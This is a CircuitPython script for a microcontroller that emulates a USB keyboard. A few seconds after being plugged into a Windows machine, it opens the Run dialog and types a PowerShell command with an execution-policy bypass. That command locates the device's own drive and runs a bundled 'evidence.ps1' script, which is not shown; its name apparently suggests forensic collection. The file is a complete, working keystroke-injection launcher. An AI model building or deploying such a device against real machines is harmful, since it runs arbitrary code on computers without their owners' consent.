
import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

DELAY_AFTER_PLUG = 5.0
TYPE_DELAY = 0.05

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

def press_combo(*keys):
    for k in keys:
        kbd.press(k)
    time.sleep(0.08)
    for k in reversed(keys):
        kbd.release(k)
    time.sleep(0.3)

def type_text(text):
    layout.write(text)
    time.sleep(TYPE_DELAY)

time.sleep(DELAY_AFTER_PLUG)

press_combo(Keycode.WINDOWS, Keycode.R)
time.sleep(1.2)

command = (
    "powershell -ExecutionPolicy Bypass -Command "
    "\"$cp=Get-Volume -FileSystemLabel 'CIRCUITPY'; "
    "if($cp){ "
    "powershell -ExecutionPolicy Bypass -File "
    "\\\"$($cp.DriveLetter):\\evidence.ps1\\\" "
    "} else { "
    "Write-Host 'CIRCUITPY drive not found' "
    "}\""
)

type_text(command)
time.sleep(0.2)
kbd.send(Keycode.ENTER)

while True:
    time.sleep(10)
